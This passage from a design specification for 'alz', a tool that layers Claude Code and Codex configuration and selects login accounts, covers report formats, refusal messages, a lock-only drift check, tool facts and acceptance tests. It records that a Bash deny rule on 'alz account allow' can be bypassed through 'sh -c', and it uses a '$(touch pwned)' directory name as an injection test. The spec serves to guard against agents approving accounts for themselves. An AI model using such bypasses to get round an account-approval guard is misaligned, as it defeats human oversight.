  here`; `the owner of the file cannot be checked on this platform`; `its path cannot be
  resolved`; `it is not a regular file of at most 1 MiB that can be read`; `it is not owned by
  you`; `group or others can write it`; `it is not valid YAML`. A file that was read but is not valid
  YAML is reported as ` (ignored: it is not valid YAML)`, never ` (read)`, and contributes
  nothing. On Windows (planned) both lines take the form that §7.13 "Account files and `alz
  account allow` on Windows" gives.
- For each valid `allowed.yaml` entry whose root does not exist here: `  stale approval:
  "<path>" does not exist here`.
- One block for `claude`, then one for `codex`. A target that resolves is `<target>: <account>
  (source: <source>) <applied>`:
  - `<account>` is the name, `default`, `default, called <default_name> here` when
    `accounts.yaml` sets `default_name`, or `set outside alz` for the source `environment`;
  - `<source>` is `use`, `environment`, `user config`, `layer` or `default`;
  - `<applied>` is what the hook applies: `<variable>=<path>`, `<variable> unset`, or
    `<variable>="<value>" kept` for a value set outside alz, `<variable>` being
    `CLAUDE_CONFIG_DIR` or `CODEX_HOME`.

  Under it comes one line for each step skipped before the one that decided,
  `  <step> step skipped (<why>)`, with `<step>` one of `use`, `user config` and `layer`:
  - use: `no alz use choice`;
  - user config: `no accounts.yaml`, `accounts.yaml is ignored`, `no folders entry for this
    directory`, `the folders entry names no <target> account`;
  - layer: `no repository here`, `the working directory is inside an account folder`, `the
    working directory cannot be resolved`, `the working directory is inside a folder
    CLAUDE_CONFIG_DIR or CODEX_HOME names`, `no allowed.yaml`, `allowed.yaml is ignored`, `this
    repository is not allowed`, `the layers name no <target> account`, and, for an allowed
    entry whose target is left out, the same.
- A target that fails closed is `<target>: fails closed (source: <source>)`, the skipped steps,
  and three lines by cause: what failed, `  the hook applies …` (or `  the hook sets no
  folder`) and `  fix: …`:
  - a name that is not an account name: `  <step> step names something that is not an account
    name; fails closed`, `  the hook sets no folder`, `  fix: use a name of lower-case letters,
    digits and '-' (or default)`;
  - `HOME` not absolute: `  <step> step names an account, but HOME is not an absolute path;
    fails closed`, `  the hook sets no folder`, `  fix: set HOME to an absolute path`;
  - a missing folder: `  <step> step names <name>, but <path> does not exist; fails closed`,
    `  the hook applies <variable>=<path> (the missing folder)`, `  fix: alz account init
    <name> (account folders here: <names>)`, or `(no account folders here)`, with the names
    joined by `, `; for `alz-blocked` the fix is `  fix: the name alz-blocked is reserved for
    the blocked folders; choose another account name`;
  - a cache miss: `  layer step skipped (cache miss: <miss>); fails closed`, `  the hook applies
    <variable>=<path> (the recorded account <name>)`, with `; that folder does not exist`
    before `)` when it is missing, or `  the hook applies <variable> unset (the recorded account
    default)`, and `  fix: alz build`;
  - anything else: `  layer step skipped (<why>); fails closed` and `  the hook applies
    <variable>=<blocked folder> (the blocked folder)`, with `<why>` and the fix: `the layers'
    account declaration changed since it was allowed` (`  fix: alz account allow`), `the layers
    no longer declare an account` (`  fix: alz account allow --remove`), `the allowed source is
    no longer in the stack` (`  fix: alz account allow`), `an allowed repository lies in a
    folder CLAUDE_CONFIG_DIR or CODEX_HOME names, so its layers are not read` (`  fix: unset
    CLAUDE_CONFIG_DIR and CODEX_HOME here, or point them outside the repository`), `several
    client layers declare an account` (`  fix: remove one of the declarations, then run alz
    build`), `layer.yaml cannot be read` or `layer.yaml is not valid` (`  fix: repair
    <path>/layer.yaml`).
- `<miss>` is one of: `a layer or the repository lies inside an account folder`, `layer.lock is
  missing`, `layer.lock cannot be read`, `a stack source is not valid`, `layer.lock has no entry
  for a layer`, `layer.lock has two entries for a layer`, `layer.lock holds a commit id that is
  not valid`, `layer.lock records another ref than layer.yaml names`, `the layer cache is inside
  the repository`, `a layer directory does not exist`, `the cache index entry is missing`, `the
  cache index entry is not valid`, `a cached layer is missing`, `a cached layer is not a
  directory`, `a layer no longer matches layer.lock`, `a layer is not valid`, `the stack is not
  valid`, `a layer or the lock cannot be read`, `XDG_CACHE_HOME points away from ~/.cache and
  mise or direnv is active here`.

Warnings go to standard error after the report, each once, with the codes of §10.1. An
`allowed.yaml` entry is named by its position and a `folders` key only quoted:
- `warning [account-home] HOME is not an absolute path, so accounts.yaml and allowed.yaml are
  ignored and no account folder is set`;
- `warning [account-foreign] <variable> was set outside alz; alz keeps it`, with `; mise or
  direnv is active here` before `; alz keeps it` when `__MISE_DIFF` or `DIRENV_DIFF` exists;
- `warning [account-xdg-relative] <variable> is not an absolute path; <file> is looked for in
  the default place`, `warning [account-file-ignored] <file> (<path>) is ignored: <reason>` and
  `warning [account-file-in-work-tree] accounts.yaml (<path>) lies inside a git work tree; keep
  it outside every repository`;
- `accounts.yaml`: `warning [account-config-shape] accounts.yaml is ignored: its top level must
  be a mapping`, `warning [account-config-shape] accounts.yaml: 'folders' must be a mapping; it
  is ignored`, `warning [account-config-key] accounts.yaml: the key "<key>" is not known and is
  ignored`, `warning [account-config-default-name] accounts.yaml: default_name must be an
  account name; it is ignored`, `warning [account-default-name-folder] accounts.yaml:
  default_name '<name>' is also the name of an account folder (~/.claude-<name> or
  ~/.codex-<name>); that folder can never be chosen`, `warning [account-config-folder]
  accounts.yaml: the folders key "<key>" is not an absolute path or ~/..., so it is ignored`,
  `warning [account-config-folder] accounts.yaml: the folders entry "<key>" must be an account
  name or a mapping of target to name, so it is ignored`, `warning [account-config-folder]
  accounts.yaml: the folders key "<key>" lies inside an account folder, or is $HOME or above
  it, so it is ignored`, and `warning [account-config-duplicate] accounts.yaml: two folders
  keys resolve to the same directory with different accounts; both are ignored`;
- `allowed.yaml`: `warning [account-allowed-shape] allowed.yaml is ignored: its top level must
  be a list`, `warning [account-allowed-entry] allowed.yaml: entry <n> is ignored (<why>)`,
  where `<why>` is `it needs exactly root, account and source`, `its root is not an absolute
  path`, `its source is not a non-empty string`, `its account is not a mapping of target to a
  valid account name`, `its root lies inside an account folder, or is $HOME or above it` or
  `its root is not a real path (alz account allow records the real path)`, and `warning
  [account-allowed-entry] allowed.yaml: entries <n>, <m> are ignored (they have the same
  root)`;
- `warning [account-manifest] <path>/layer.yaml cannot be used (it cannot be read, parsed or is
  too large)`, or `(its stack is not valid)`, `; the walk for the repository stops here`;
- `warning [account-declaration-ignored] the layer "<name>" ("<source>") declares an account but
  may not, so it is ignored: <reasons>`;
- `warning [account-changed] the account declaration changed since it was allowed: was <map>
  from "<source>", now <map> from "<source>"`, where `<map>` is `<target>=<name>` for each
  target in order, joined by `, `.

It exits 0 when every target resolves, warnings included, 1 when one fails closed, and 2 for a
usage error.

**`alz account allow` and `alz account allow --remove`.** Text from the repository is quoted as
§10.1 class 2 (`"<…>"`, every character other than printable ASCII as `\u{XXXX}`), `<root>` is
the repository's real root with `~` for `$HOME`, and `<map>` is as above. A refusal is
`error [account-allow] <text>` on standard error with exit 1, and changes nothing. On Windows
(planned) both refuse first, with the text of §7.13 "Account files and `alz account allow` on
Windows" and exit 69. The refusals are:
- `<command> must be run by a person at a terminal: <reasons>`, where `<command>` is `alz
  account allow` or `alz account allow --remove` and `<reasons>` joins with `; ` each that
  applies: `standard input is not a terminal`, `standard error is not the terminal that
  standard input is`, `an agent session is running here (<markers>
  set)`, the markers by name in §7.13's order, joined by `, `. With `CLAUDECODE` among them the
  next line is `Claude Code also sets CLAUDECODE in an IDE's integrated terminal; run alz
  account allow in a terminal window outside the IDE`, and the last is `nothing was changed`;
- `HOME is not an absolute path; nothing was changed`;
- `repository: none (<why>); run it inside a repository`, with `<why>` as in `alz account
  which`;
- `repair <root>/layer.yaml first; it cannot be used`;
- `<state>; nothing was changed`, where `<state>` is `allowed.yaml is ignored (<reason>); fix it
  or delete it, alz does not repair it`, `allowed.yaml is not a list; fix it or delete it, alz
  does not repair it`, or `allowed.yaml has entry <n>` (`entries <n>, <m>`) `that alz ignores
  (alz account which warns about them); fix them or delete the file, alz does not repair it`;
- `allowed.yaml cannot be written: <problem>`, and for `--remove` `allowed.yaml cannot be
  changed: <problem>`, for the writer's checks of §7.13 "Both files";
- `allow` only: `the layer cache cannot be verified (<miss>); run alz build; nothing was
  changed`; `several client layers declare an account (<names>); remove one declaration, then
  run alz build; nothing was changed`; `the layers name no account here; nothing was changed`,
  with `; to withdraw the earlier approval run: alz account allow --remove` when this root has
  an entry; `the name alz-blocked is reserved for the blocked folders; the layer must name
  another account; nothing was changed`; `the declaration changed while you were confirming;
  run alz account allow again`.

A declaration inside the repository is printed as for `alz account which`, as `warning
[account-declaration-ignored] …`. `allow` prints `already allowed: <root>` and exits 0 when the
entry equals the declaration. Otherwise standard output gets the offer:
- `repository: <root>`, then `accounts the layers name:` and for each target `  <target>: <name>
  (the account folder exists)`, `(the account folder does not exist yet)` or `(the default
  account)`, or `  <target>: not named by the layers (the other sources decide)`;
- `declared by the layer "<name>", stack entry <n>`, counted from 1, then `  source as written:
  "<source>"`, `  ref: "<ref>"` when the source has one, `  revision: <commit>` or `  revision:
  none (unpinned path: layer)`, and `  recorded source: "<source>"`;
- `currently allowed: <map> from "<source>"` when this root's entry differs;
- `Claude Code and Codex started here will use these accounts' logins and MCP connections.`

Then one prompt on standard error for each distinct name, in target order: `Type <name> to allow
it for "<root>" (source "<source>"): `, with the real root unshortened. An answer that is not
the name, the end of input or Ctrl-C (§7.13) prints `not confirmed; nothing changed` on standard
error and exits 1. After a write: `allowed: <root> uses <map> from "<source>"`, then for each
named account whose folder does not exist `note: the <target> account folder for <name> does
not exist yet; create it with: alz account init <name>`, and exit 0.

`--remove` prints `nothing to remove: <root> has no entry in allowed.yaml` and exits 0 when
there is no file or no entry. Otherwise it prints `repository: <root>`, `allowed now: <map>
from "<source>"` and `removing it sends this repository back to the default account unless
accounts.yaml names one`, asks with `Type <name> to remove it for …` as above, and prints
`removed the entry for <root> from allowed.yaml`.

**The account note.** `alz build`, after its summary line, and `alz check`, when its comparison
found nothing, print at most one `note [account-allow] <text>` line on standard error, only
when standard input is a terminal and no agent-session marker is set, and never for a root at
or above `$HOME`, inside an account folder or inside a folder `CLAUDE_CONFIG_DIR` or
`CODEX_HOME` names. Neither standard output nor the exit code changes. `<text>` is:
- `the layer "<name>" names <map>; it applies only after you run: alz account allow`, for a
  repository that is not allowed;
- `the account declaration changed since it was allowed: was <map> from "<source>", now <map>
  from "<source>"; run: alz account allow`;
- `this repository is allowed an account that its layers no longer name; run: alz account allow
  --remove`;
- `the layers name an account, but <state>; then run: alz account allow`, with `<state>` as for
  `alz account allow`;
- `the account declaration was not checked: <miss>`, on a cache miss, and only when the merged
  configuration names an account.

### 10.4 Checking against the lock alone

`alz check` rebuilds the stack, so it reads every layer: it fetches `git:` and `github:` layers,
runs git and reads `path:` layers outside the repository. A repository that stacks a private
layer would need a credential for that layer in its CI. `alz check --lock-only` compares the
repository with `layer.lock` alone. It shows that the committed generated files are unedited and
are the ones the lock lists. It does not show that the lock matches the layers.

**What it reads.** `layer.yaml`, `layer.lock`, the files the lock lists, the folders the targets
manage, `.gitattributes`, `.gitignore`, the folders searched for `AGENTS.override.md` (§4.3) and
each unpinned `path:` layer inside the repository, all through the repository root as `alz check`
reads them (§4.3 "Links", "What the writer compares"), and, when `layer.yaml` has `docs` (planned,
TASK-180.5), what the docs check reads (§9.5). It never reads a layer outside the
repository, the layer cache or the account files (§7.13), never runs git, except the docs check's
one `git ls-files` on this repository's index (§9.5 "The sources folder"), and never uses the
network; the environment is read only to refuse account folders, as every command does. It makes no write and creates no folder, the cache's included.
The manifest and the lock are read and validated as for every command (§5.2, §5.3 "Reading the
lock"); an invalid one stops the command with its error.

**What it compares.** The protected set and the managed folders are the ones a build uses: the
targets' patterns and folders and the `protected_paths` of `layer.yaml` (§4.5, §8.0). Then:
1. each path the lock lists under `files` must be a regular file whose bytes hash to the value
   recorded there (§5.3). A path that is absent is `missing`, other bytes are `differs from
   layer.lock`, and a link, a path under one, an entry that is not a regular file or one larger
   than 1048576 bytes is the collision of §4.3;
2. no file in a folder the targets manage may be missing from the lock's `files`, unless it is
   protected. Such a file is `is not listed in layer.lock`;
3. the `.gitattributes` block must be the one a build whose generated paths are the lock's `files`
   would write (§4.3), unless a protected path covers `.gitattributes`. An `AGENTS.override.md`,
   and marker lines of `.gitignore` or `.gitattributes` that do not make one block, are collisions
   as in `alz check`;
4. the lock must be the text alz writes for its values (§5.3), and its `layers` must be the stack
   of `layer.yaml`: as many entries, in stack order, each with the `source` as the manifest writes
   it. Each unpinned `path:` layer inside the repository must still have the `contentHash` the lock
   records for it, computed as §5.3 says;
5. the lock must not list a path a build never lists: a protected path, `layer.yaml`, a file of a
   `path:` layer inside the repository, `layer.lock`, `.gitignore` or `.gitattributes`. Such a path
   is never opened.

**What it does not prove.** That the lock matches the layers it names: their commits, their
content and so the generated bytes. That the executable bit of a generated file is right, since
the lock does not record it. The settings of `layer.yaml` other than its stack, `protected_paths`,
`options.commit_generated` and `docs`. The commit identity (§9.4). Any check a build makes on the layers:
the schema, the leak guard and secret scan (§9.2), the security floor (§9.3), the merge rules and
the budgets (§7). A pinned `path:` layer and a `path:` layer outside the repository are not
compared.

**Output.** Diagnostics go to standard error in this order: the paths of steps 1 and 2 in name
order (§6), the collisions, the `.gitattributes` line, then the lines about the lock.
- `error [check] <path>: missing`, `error [check] <path>: differs from layer.lock` and
  `error [check] <path>: is not listed in layer.lock`;
- each collision as `alz build` prints it (§10.3);
- `error [check] .gitattributes: the agent-layerz block is missing or out of date`;
- `error [check] layer.lock: lists <path>, which a build never generates`,
  `error [check] layer.lock: out of date: its layers are not the stack of layer.yaml`,
  `error [check] layer.lock: out of date: layer '<name>' changed since the lock was written` and
  `error [check] layer.lock: out of date: it is not the text alz writes`.

A missing lock is `error [check] layer.lock: missing`, and nothing else is compared. After any
difference found by the comparison, and after a missing lock, comes `check failed: run \`alz build\`
and commit the result`; an invalid `layer.yaml` or lock, an in-repository layer that cannot be
walked and `commit_generated: false` stop the command with their error alone. Otherwise it prints `check
passed (lock only): <n> generated files match layer.lock; the layers were not read` on standard
output, where `<n>` counts the lock's `files`. The exit codes are those of §10.1: 0 when it
passed, warnings included, 1 for any error, 2 for a usage error, 70 for an internal failure.
Paths and names are printed stripped (§10.1, class 1). *Planned (TASK-180.5):* with `docs`, the
docs check's findings come after the lines about the lock, and when only they failed the last line
is the one `alz check` prints for them (§10.3).

**Identity, account note and committed output.** The commit identity (§7.12) and the account
(§7.13) are declared by layers, which `--lock-only` does not read, so neither the identity step
(§9.4) nor the account note (§10.3) runs. `--skip-identity` may be given with it and changes
nothing. With `options.commit_generated: false` the generated files are not committed, so there is
nothing to compare: the command is the error `check` at `layer.yaml`, with the message `--lock-only
compares committed output, and options.commit_generated is false; run alz check`, and exit 1.

**A drift check, not a security check.** The lock is repository content and untrusted (§5.3, §9).
Whoever can change a generated file in a change can change its hash in the lock too, so an edited
lock with edited files passes. `--lock-only` catches hand edits, a lost or extra generated file
and a repo layer changed without a rebuild. It does not show that the generated files carry the
security items of the layers (deny rules, locked hooks, the floor). A repository that relies on
them still runs the full `alz check` where the layers can be read, such as on its protected branch
or on a schedule, or reviews the generated files in every change. The README says the same.

`--lock-only` is a new option of a built command, so it ships with a minor version and a CHANGELOG
entry. The lock format and the generated output do not change.

---

## 11. Coexisting with native plugins

- Native plugin systems (Claude Code plugins/marketplaces, Codex plugins) stay usable.
  Plugin items are namespaced natively, so they can't take part in overrides. Treat them as
  **external dependencies**, declared in `settings.yaml` under the target, and keep layered
  items out of plugins.
- Optional later: `alz export-plugin <layer>` packages a layer as a native plugin, for
  people who want just one public layer without this tool.

---

## 12. Facts to verify before implementing (do not trust this spec blindly)

Check each against the installed version's `--help`, docs and a smoke test, and record the
findings in `docs/target-facts.md` with the version and date:

1. Claude Code: subagent frontmatter fields (`tools`, `skills` format, `model`, isolation
   field name, memory, permission mode, hooks in frontmatter).
2. Claude Code: same-name precedence for agents (expected: project > user > plugin) and for
   skills (expected: personal > project). This is what §8.4 exists to neutralise.
3. Claude Code: does `CLAUDE.md` `@import` work for `AGENTS.md`, and is `AGENTS.md` now read
   natively? If it is, still generate the thin `CLAUDE.md`, but avoid loading it twice.
4. Claude Code: hook event names, JSON shape, how hook arrays merge across scopes, and the
   project-dir environment variable.
5. Claude Code: whether skills load from parent directories and from nested `.claude/skills`,
   so that an ancestor folder (e.g. a client root) doesn't inject unexpected skills.
6. Codex: custom agent TOML schema and location, skills lookup order, `AGENTS.md` merge order,
   `AGENTS.override.md` behaviour, hooks support, MCP config keys.
7. Both: how an unsupported item is handled (it must not break startup).
8. Both: the setting that grants access to an additional directory (Claude Code
   `additionalDirectories` / `--add-dir`, the Codex equivalent), and whether skills, rules
   or instructions inside that directory get loaded as a side effect. If they do, the hub
   must not contain `.claude/` content that conflicts with the code repos.
9. Claude Code: the path-scoped rules format (`.claude/rules/*.md`, `paths:` frontmatter)
   and the subagent `memory` field / memory dir location (to protect it, §4.5).
Items 10 to 21 are for account selection (§7.13). They are recorded in
`docs/target-facts.md` §12, checked 2026-11-22 on macOS with Claude Code 2.1.323, Codex
0.169.0 (and its source at that tag) and mise 2026.9.1 (TASK-50.7). Its §12.1 lists what
they changed here (C1 to C13), and its §12.2 the checks only the owner can run, because they
need a real login, a second account or Linux (O1 to O7). The summary after each item says
what was found and what is still open.
Account resolution also relies on the integrity of the layer cache, which is not a tool fact:
`alz build` checks cache reads against the lock and git cache keys are unambiguous (§5.3, §6).

10. Claude Code: `CLAUDE_CONFIG_DIR`. That it is read only at start, so a running session
    keeps its account; where logins, workspace trust and per-project state live with it unset
    and set; and that trust is per account folder. *Recorded:* with it set, every `~/.claude`
    path and `.claude.json` live in the folder; trust is in that `.claude.json`, so it is per
    folder; `CLAUDE_CONFIG_DIR=~/.claude` is a different account from the variable unset.
    *Open:* whether a running session changes folder when a settings `env` sets the variable
    (O4; §7.13 "Values set outside alz"), and a second account asking for trust again (O1).
11. Codex: `CODEX_HOME`. That it is read only at start, and where logins, project trust and
    `config.toml` live. *Recorded:* a set value must be an existing directory and is resolved
    to its real path, and an empty one counts as unset; logins (`auth.json` by default, or a
    keyring entry keyed to the folder), `config.toml` and project trust are per folder; no
    config key sets the variable (source, not checked exhaustively).
12. Both, on macOS and on Linux separately: whether a login kept in the macOS Keychain or a
    Linux keyring is stored under an item keyed by the variable, so two account folders
    never share one login. *Recorded:* yes for both tools' own logins on macOS: Claude's
    docs key the Keychain entry to the folder (or use `.credentials.json` in it), and Codex's
    source keeps `auth.json` in the folder by default, or a keyring entry keyed to it.
    Claude logins kept outside the folder are shared by every folder (C3; §7.13 "Logins kept
    outside the account folder"). *Open:* Linux (O2).
13. Both: whether a tool started with the variable set still reads the default folder
    (`~/.claude`, `~/.claude.json`, `~/.codex`) as a fallback. *Recorded:* neither does
    (smoke test); Claude's profiles in `~/.config/anthropic` are shared (C3).
14. Both: which shared items (§7.13) work as symbolic links, and whether the tools write
    through a linked item or replace the link with a file or folder. *Recorded:* Claude's
    `agents/`, `commands/`, `skills/`, `plugins/`, `CLAUDE.md` and `settings.json` and Codex's
    `AGENTS.md` and `skills/` work as links, and both tools write through them (smoke test);
    per-entry skill links load in both. A whole-folder link also shares claude.ai's synced
    folders (C4), Codex's `skills/.system/` (C5) and plugin install paths (C10). *Open:*
    Codex `sessions/` and `memories/` (O7); Claude `projects/` as a link and per-entry links
    in Claude's `plugins/`, which were not tested (TASK-50.5 records both).
15. Both: whether project settings (Claude `env`, Codex `shell_environment_policy`) can
    change the variable, and whether hooks, the shell tool and MCP servers inherit it.
    *Recorded:* Claude drops the variable from project and local `env`, but user,
    `--settings` and managed settings can set it (C6); its hooks, Bash tool and stdio MCP
    servers inherit it. Codex finds its folder before it reads any config, but
    `shell_environment_policy`, from a trusted project config too, changes or drops the
    variables for its shell commands (C12; §7.9); its hooks inherit them and its stdio MCP
    servers do not (C12; §7.13 "What a session passes on"). *Open:* observing Codex (O5).
16. Both: which settings or config keys carry credentials or pin the login, so they stay per
    account. *Recorded* (not exhaustive): Claude `apiKeyHelper`, `env` tokens,
    `forceLoginMethod`, `forceLoginOrgUUID`, `otelHeadersHelper`, `sandbox.credentials.*`;
    Codex `forced_login_method`, the two credential-store keys and MCP server headers and
    token variables. `--share settings.json` shares the Claude keys (§7.13).
17. Both: where MCP OAuth tokens live. *Recorded:* Claude keeps them in its per-folder
    credential store, not in `.claude.json` (C1). Codex keeps them in the OS keyring by
    default, keyed by server and not by folder, so every `CODEX_HOME` shares them (C2, from
    source; O3). The owner has deferred C2; §7.13 records it as a known limit.
18. Both: what each tool does when its variable points at a folder that does not exist
    (creates it, starts logged out, or refuses to start), and which file modes it creates
    there. This records the behaviour; it does not change §7.13, which sets the variable
    either way. *Recorded:* Claude creates the folder (mode `0755`) and starts logged out;
    Codex refuses to start and creates nothing (C8). So `~/.claude-alz-blocked` can come to
    exist, and `alz doctor` warns about it (§7.13).
19. Both: which environment variables mark an agent session (in the tool's shell commands,
    hooks and MCP servers), so `alz account allow` can refuse to run inside one.
    *Recorded:* the markers §7.13 "Agent-session markers" names (C7). Claude also sets
    `CLAUDECODE` in IDE terminals; Codex sets no marker in stdio MCP servers. *Open:* the
    Codex names come from source only (O5).
20. mise and direnv: whether each leaves a variable that shows which variables it set.
    *Recorded:* mise leaves `__MISE_DIFF` (also in the children of `mise exec` and
    `mise run`) and direnv `DIRENV_DIFF`; each encodes every variable the tool set with its
    value, secrets included, in a format that is not a stable interface (C11). *Decided*
    (decision-17): alz checks only that these variables exist, never reads or decodes them,
    and its warnings say only that mise or direnv is active (§7.13 "Values set outside alz",
    "Both files").
21. Both: whether Claude Code and Codex permission or sandbox rules can deny reads and writes
    to `~`-relative paths (such as `~/.config/agent-layerz/**`), and whether a Bash deny rule
    such as `bash:alz account allow*` can be bypassed through `sh -c` or another wrapper.
    *Recorded:* Claude rules accept `~/` paths, and a Bash deny rule is not a boundary:
    `sh -c`, a full path or a script bypasses it (C13; §7.13 "Limit"). Codex deny-read
    patterns accept `~/`. *Open:* how far Codex rules reach (O6).

Each adapter declares the version range it was verified against, and `alz doctor` warns
when the installed tool is outside that range.

---

## 13. Acceptance tests

The tool is done when all of these hold. Rust tests prove them (decision-39), and the fixture
repositories they build are under `fixtures/`:

1. **Determinism:** building twice gives byte-identical output, and `alz check` passes.
2. **Instruction stacking:** personal + client + repo produce one `AGENTS.md` with three
   headed sections in order. `mode: remove` drops a block.
3. **Agent overlay:** a base `architect` from layer 1, plus a skills overlay from layer 2,
   plus a body overlay from layer 3, gives one agent with the merged skills and three body
   sections. `alz explain agent architect` shows all three sources.
4. **Tool narrowing:** an overlay that adds a tool fails, and one that removes a tool passes.
5. **Skill override:** a repo `stack-conventions` replaces the personal one, even when a
   same-name skill exists in a user dir (the doctor reports the collision).
6. **Slots:** a missing slot fails with `strict_slots: true` and produces a stub plus warning
   with `false`.
7. **Permission floor:** a repo layer removing a personal deny fails. Allow lists combine.
8. **Locked hook:** disabling a locked hook fails, and disabling an unlocked one works.
9. **MCP allowlist:** a server defined but not enabled doesn't appear in any output.
10. **Leak guard:** a public layer containing a forbidden pattern or a fake token fails `lint`.
11. **Visibility:** a public layer extending a private one fails.
12. **Account independence:** with `CLAUDE_CONFIG_DIR` (or equivalent) pointed at two
    different empty account dirs, the effective agents and skills listed by each tool are
    identical.
13. **Two targets:** the same fixtures produce valid output for both `claude` and `codex`.
    Both tools start in the fixture repo without config errors (where the tool is installed).
14. **Non-destructive:** an existing hand-written `.claude/agents/foo.md` makes the build fail
    with a clear message, and `--adopt` moves it into `.layer/agents/`.
15. **Protected paths:** files under `.claude/agent-memory/`, `backlog/`, `docs/` and `specs/`
    are byte-identical before and after a build, even when a layer ships a file at the same path.
16. **Hub:** a two-repo fixture with a hub resolves `path:../hub/layer@layer-v0.1.0`. Each repo's
    output grants the hub as an additional directory. A doc commit in the hub after that tag
    doesn't change either repo's build. `doctor` warns about a `CLAUDE.md` at the client root.
17. **Path-scoped rules:** a repo `rules/backend.md` overrides the personal one, and an
    `extend` rule combines `paths`.
18. **Commit identity** (§7.12, §9.4): in a git repo whose global config holds a wrong
    identity (reserved domains only, e.g. `ci@example.invalid`), `alz build --adopt` adds the
    declared identity to `.git/config` and leaves the global file byte-identical; a second
    build changes nothing and the output stays byte-identical. A private `kind: client`
    layer outside the repo overrides the personal identity (e.g. with `owner@client.example`),
    and the Commits section and reports name that layer. A declaration in the repo layer
    (even with `kind: client`), a group layer, a public `client` layer, a `path:` symlink
    inside the repo that points outside it, or a second client layer fails the build and
    names the layer. `alz check` fails on a wrong global, local or environment identity,
    naming only the layer, the scope and the source; no output contains the wrong value. A
    local value that differs is never replaced. An identity with a newline, control character
    or leading `-`, a name that git would trim (edge `.` `,` `;` and the like), a backslash or
    an invisible format character fails before any git command. A `git:` local path or
    `file://` layer, a case variant of an in-repo path and a link into the repo count as inside
    it. A `.git/config` that is a symlink, a gitfile `.git`, or a repo root inside another work
    tree gets no write; the report still names the source of a wrong value, and a name with an
    apostrophe gets no shell command. Without a declaration, `AGENTS.md` has no Commits
    section.

Items 19 to 24 cover account selection (§7.13); each names its task, and the parts that are not
built yet say so. The numbers in this list are not fixture numbers. Their tests use a fake
`HOME`, `XDG_CONFIG_HOME`, `XDG_STATE_HOME` and `XDG_CACHE_HOME`, never a real account folder.
They remove `__MISE_DIFF`, `DIRENV_DIFF` and the agent-session markers (§7.13) from the
environment unless a case sets them, because `mise run` and an agent session pass them on.

19. **Account resolution** (TASK-50.10): `alz account which` reports each source per target
    (`use`, `environment`, `user config`, `layer`, `default`) and the paths of both files. A
    `folders` entry matches whole path segments and the longest one wins. A symlinked path, a
    case variant on a case-insensitive file system and a nested stack manifest each resolve
    to the right root, and a `layer.yaml` without `stack` is skipped. A missing named account
    folder fails closed; a missing default folder never fails. A user config inside the
    repository, writable by group or others, or under a parent directory below `$HOME` that
    group or others can write is ignored with a warning, and so is an `allowed.yaml` entry
    with a relative root or an account name that breaks the rule. With `__MISE_DIFF` or
    `DIRENV_DIFF` set, a user config located by an `XDG_CONFIG_HOME` other than the default is
    ignored with a warning that says mise or direnv is active, and one at the default location
    is read. A `layer.yaml` on the way to the root that cannot be read (invalid YAML, over
    1 MiB, past the alias limit, a link, a folder, unreadable, or a stack that fails the
    schema) stops the walk: an allowed root fails closed on the blocked folder, and a root
    that is not allowed gets the default account, never the outer repository's. A cache that
    `XDG_CACHE_HOME` moves away from `~/.cache` while `__MISE_DIFF` or `DIRENV_DIFF` exists is
    a cache miss, and a repository that only contains a configured account folder fails
    closed. A marker string in those variables appears in no output, and the resolver
    reads only the names it lists from the environment. The command runs no git and writes
    nothing, opens no file of the stack for a repository that is not allowed, and prints no control character
    for a directory or source whose text holds them. Build output is byte-identical with and
    without account settings.
20. **Account allow** (TASK-50.11): in a fresh clone whose stack names an account, tools start
    on the default account; `alz build` on a terminal prints the allow command, and prints
    nothing about it with an agent-session marker set. `alz account allow` without a
    terminal, or with any one of the six agent-session markers set (each tested, an empty
    value included), refuses and writes nothing, and so does a run whose standard error is a
    pipe or another terminal than standard input; on a terminal
    it accepts only the typed account name, and input typed before the question is shown never
    answers it. After `allow` the named account applies, and a
    ref bump of the declaring layer keeps it. A changed per-target map (a target added or
    removed included) or declaring source skips step 4 for every target, and
    `alz account which` warns with the old and new values. When a named account fails
    closed, `alz account which` prints `layer step skipped (<reason>); fails closed`, what
    the hook applies and the fix command (TASK-50.10). A pinned `path:` layer resolves through the cache
    index; a lock `sha` that is not 40 or 64 hex characters, an index entry for another path,
    a malformed index entry, a symlinked index entry, and a layer whose content hash differs
    from the lock are each a cache miss, and the hint says only to run `alz build`. The cache
    index and the cache misses hold at the reader level too (TASK-50.9), also for a cache entry
    that is missing or a link, a lock that is missing, unreadable or has a missing or duplicate
    entry, a layer directory or repository root inside an account folder, and a layer inside the
    repository that is edited, oversize or unparsable (read only to warn, never a miss). In a
    repository that is not allowed, resolution reads no file of its stack. No resolution
    command runs git. Concurrent writes, twelve processes at once, leave one sorted entry per
    root, and `alz account allow --remove` removes only this root's entry. The typed answer is
    read only from the terminal: only the terminal module reads standard input, and a run with a
    pipe, or with no standard input, refuses. It accepts in a terminal window and refuses in an
    IDE terminal with Claude Code. Each unsafe state of `allowed.yaml` (group- or other-writable file or
    directory, a parent below `$HOME`, `XDG_STATE_HOME` inside the repository, in an account
    folder or moved under mise or direnv, a folder or FIFO in place of the file, over 1 MiB,
    invalid YAML, a top level that is not a list, an ignored entry, a dangling link, a relative
    `$HOME`, an unknown user id, a file in a git work tree, a link to a file that is not empty,
    `[]` or alz's own) refuses and leaves the state directory byte-identical. What `allow` shows
    and asks about is escaped, not stripped: a zero-width character or a look-alike letter in a
    source prints as `\u{XXXX}`, and the prompt itself names the root and the source. Every
    write is under the state directory, and no subprocess runs.
21. **`alz run`** (TASK-50.3): for `claude` and `codex`, with and without `--account`,
    arguments and the exit code pass through. An unknown tool or account, a missing named
    folder whether named or resolved, and a cache miss, a changed declaration or a recorded
    source no longer in the stack in an allowed repository each fail before anything starts,
    never on the default account, and name the fix. A variable set outside alz is kept with a
    `set outside alz` warning unless `--account` is given; with `__MISE_DIFF` or `DIRENV_DIFF`
    set, the warning adds `mise or direnv is active here`, and no output contains the marker
    string the test puts in their values. A forged `ALZ_USE_CLAUDE` in the environment
    changes nothing.
22. **Shell hook** (TASK-50.6): in zsh and bash, the hook sets the variables and markers after
    a `cd` into a configured repository and unsets them on leaving; `alz use` survives a `cd`
    until `--reset` and exports no variable; a forged `ALZ_USE_CLAUDE` changes nothing; a
    foreign value is kept with one warning, which adds `mise or direnv is active here` when
    `__MISE_DIFF` or `DIRENV_DIFF` is set and never shows their values. When a named account
    cannot apply, the hook warns
    and sets the missing named folder, the recorded account (cache miss, same source) or the
    blocked folder; a newly declared account or the default account is never set. The
    evaluated output holds only `export NAME='…'` and `unset NAME` lines. A directory named
    `$(touch pwned)` and a layer name containing ESC create no file and put no control
    character on the terminal.
